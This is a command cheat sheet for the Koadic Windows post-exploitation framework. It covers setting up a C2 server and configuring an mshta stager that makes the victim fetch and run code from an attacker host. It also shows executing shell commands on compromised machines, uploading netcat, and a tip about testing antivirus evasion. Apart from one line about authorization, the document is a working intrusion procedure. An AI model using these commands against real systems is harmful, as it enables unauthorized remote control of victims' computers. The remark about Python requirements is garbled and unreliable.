# Introduction

+ Koadic (or COM Command & Control) is a Windows post-exploitation C2 that lives in JavaScript.
+ Similar in spirit to Metasploit or Empire, but uses JS/VBScript to load implants called "zombies".
+ Stagers bootstrap the payload from the server to the target (e.g., mshta) with minimal footprint.
+ Ideal when PowerShell is blocked, since mshta/rundll32-style loaders still often work.

# Commands

1. **Clone and start the Koadic server:**
```bash
$ git clone https://github.com/zerosum0x0/koadic.git
$ cd koadic
$ python3 koadic.py
```

2. **Set the default stager to mshta and launch it:**
```bash
$ set ENDPOINT kiddyc
$ set SRVHOST 192.168.1.10
$ set SRVPORT 9999
$ run
```
+ This prints an `mshta.exe http://192.168.1.10:9999/kiddyc` command for the victim.

3. **Run the stager on the Windows target:**
```bash
$ mshta http://192.168.1.10:9999/kiddyc
```
+ A zombie (z0) checks in and appears in Koadic's session list.

4. **List zombies and jump into one:**
```bash
$ zombies
$ use 0
```

5. **Execute common post-exploitation implants:**
```bash
$ execshell cmd.exe /c whoami
$ upload /tmp/nc.exe C:\\Windows\\Temp\\nc.exe
```

## Options

+ `SRVHOST` / `SRVPORT` are the callback address/port the zombie connects back to.
+ `ENDPOINT` is the URL path served to the stager (arbitrary string, e.g., `kiddyc`).
+ Stager types include `mshta`, `rundll32`, `regsvr32`, `wmiexec` — pick per target restrictions.

## Notes

+ Authorization: use Koadic only against systems you have explicit permission to attack.
+ Kali install: `apt install koadic` (available in Kali repos), or clone from GitHub.
+ Arch: `yay -S koadic` from the AUR; requires Python 3 with ` requests`-free (plain stdlib) usage.
+ Because mshta loads JS into `mshta.exe`, AV may flag it; test evasion payload combos first.
